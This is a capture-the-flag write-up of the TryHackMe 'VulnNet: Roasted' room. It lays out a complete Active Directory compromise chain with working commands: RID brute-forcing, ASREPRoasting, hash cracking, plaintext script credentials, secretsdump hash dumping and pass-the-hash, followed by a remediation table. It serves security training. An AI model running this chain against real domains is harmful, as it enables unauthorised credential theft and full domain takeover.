# TryHackMe — VulnNet: Roasted

**Platform:** TryHackMe
**Difficulty:** Easy
**OS:** Windows (Active Directory Domain Controller)
**Domain:** `vulnnet-rst.local`
**Skills:** Null-session SMB/RID brute-forcing, ASREPRoasting, offline hash cracking, SMB NETLOGON share enumeration, plaintext credential disclosure in a logon script, DCSync/full hash dump, pass-the-hash

> This writeup redacts credentials and NTLM hash values, keeping the method visible without handing over the room's answers directly.

## Summary

VulnNet: Roasted is an easy-rated Active Directory room that cleanly demonstrates a very common real-world AD compromise chain. Guest/null SMB access allows brute-forcing the domain's RIDs to recover a full user list, one of whom has Kerberos pre-authentication disabled — enabling ASREPRoasting and a cracked password. That account can read the NETLOGON share, where a login/reset script contains a second account's credentials in plaintext. That second account, in turn, has enough access to dump every credential hash in the domain, including the Administrator's — which is used directly via pass-the-hash for final access.

## Enumeration

### Nmap

A typical Active Directory Domain Controller port profile was identified (53, 88, 135, 139, 389, 445, 464, 3268, etc.), confirming the domain **`vulnnet-rst.local`** via LDAP/Kerberos banners. This was added to `/etc/hosts`.

### SMB Enumeration — Guest/Null Access

```bash
smbclient -L //10.10.80.177
crackmapexec smb 10.10.80.177 -u 'guest' -p '' --shares
```

Several shares were readable with a blank guest login, including **`IPC$`**, **`NETLOGON`**, and **`SYSVOL`**.

### RID Brute-Forcing

With `IPC$` accessible, RID brute-forcing was used to enumerate the full local/domain account list via RPC SID lookups:

```bash
crackmapexec smb 10.10.80.177 -u 'guest' -p '' --rid-brute
```

This returned a complete set of domain accounts, including:

```
Administrator, Guest, krbtgt, enterprise-core-vn,
a-whitehat, t-skid, j-goldenhand, j-leet
```

## Initial Access

### ASREPRoasting

With a valid username list in hand, ASREPRoasting was attempted:

```bash
GetNPUsers.py vulnnet-rst.local/ -usersfile users.list -dc-ip 10.10.80.177
```

The account **`t-skid`** had Kerberos pre-authentication disabled, returning a crackable AS-REP hash:

```
$krb5asrep$23$t-skid@VULNNET-RST.LOCAL:...
```

### Cracking the Hash

```bash
hashcat -m 18200 hash.txt /usr/share/wordlists/rockyou.txt
```

This recovered the plaintext password:

```
t-skid : [REDACTED]
```

(A follow-up attempt at Kerberoasting using `t-skid`'s credentials against SPN-bearing accounts did not yield anything further on this occasion.)

### NETLOGON Share — Plaintext Credential Disclosure

With valid credentials, the NETLOGON share was accessed:

```bash
smbclient //10.10.80.177/NETLOGON -U t-skid --password '[REDACTED]'
```

A file, **`ResetPassword.vbs`**, was found and downloaded. Reading its source revealed hardcoded, plaintext credentials for a second account directly embedded in the script — a common and risky pattern for legacy logon/administrative scripts:

```vbscript
strUserNTName = "a-whitehat"
strPassword = "[REDACTED]"
```

### Foothold

```bash
evil-winrm -i 10.10.80.177 -u a-whitehat -p '[REDACTED]'
```

This provided a shell as **`a-whitehat`**, and the user flag was retrieved.

## Privilege Escalation

Checking this account's access against SMB shares showed considerably more privilege than `t-skid` had:

```bash
crackmapexec smb 10.10.80.177 -u 'a-whitehat' -p '[REDACTED]' --shares
```

`a-whitehat` had **read/write access to `ADMIN$` and `C$`** — a strong indicator of effective local administrator rights on the Domain Controller.

### Exploitation — Full Domain Hash Dump

With this level of access, Impacket's `secretsdump.py` was used to dump every credential hash from the domain (via a combination of remote registry access and, where available, DRSUAPI/DCSync-style replication):

```bash
secretsdump.py vulnnet-rst.local/a-whitehat:'[REDACTED]'@10.10.80.177
```

This returned NTLM hashes for every domain account, including the **Administrator**. The hash was used directly for authentication (pass-the-hash), without needing to crack it:

```bash
evil-winrm -i 10.10.80.177 -u Administrator -H "<ntlm-hash>"
```

This provided full administrative access. The root flag was retrieved, confirming full domain compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Guest/null SMB access allowing RID brute-forcing | Anonymous/guest sessions could enumerate the complete domain account list via RPC | Disable guest access to SMB and restrict anonymous RPC enumeration (`RestrictAnonymous`) |
| ASREPRoasting | `t-skid`'s account had Kerberos pre-authentication disabled | Enable Kerberos pre-authentication for all accounts unless there's a specific, well-understood reason not to |
| Weak, crackable password | `t-skid`'s password was present in common wordlists | Enforce strong, randomly generated passwords |
| Plaintext credentials in a logon script | `ResetPassword.vbs`, stored on NETLOGON (readable by any authenticated user), contained a second account's password in plaintext | Never hardcode credentials in logon scripts or any file on a broadly-readable share; use managed service accounts or a credential vault instead |
| Excessive privilege on `a-whitehat` | The account had write access to `ADMIN$`/`C$`, effectively granting local administrator-equivalent rights | Apply least privilege; regularly audit which accounts hold administrative-equivalent access, especially ones obtained incidentally via scripts or shares |
| Full domain hash dump / pass-the-hash viable for Administrator | No mitigations in place to prevent full credential extraction once administrative access was obtained, nor to block NTLM hash reuse | Enable Credential Guard; monitor for DCSync-style replication requests from non-DC hosts; restrict NTLM authentication in favor of Kerberos where feasible |

## Tools Used

- `nmap` — port/service scanning
- `smbclient` / CrackMapExec — SMB share and RID enumeration
- Impacket (`GetNPUsers.py`, `secretsdump.py`) — ASREPRoasting and full hash dumping
- Hashcat — offline hash cracking
- `evil-winrm` — remote access and pass-the-hash authentication
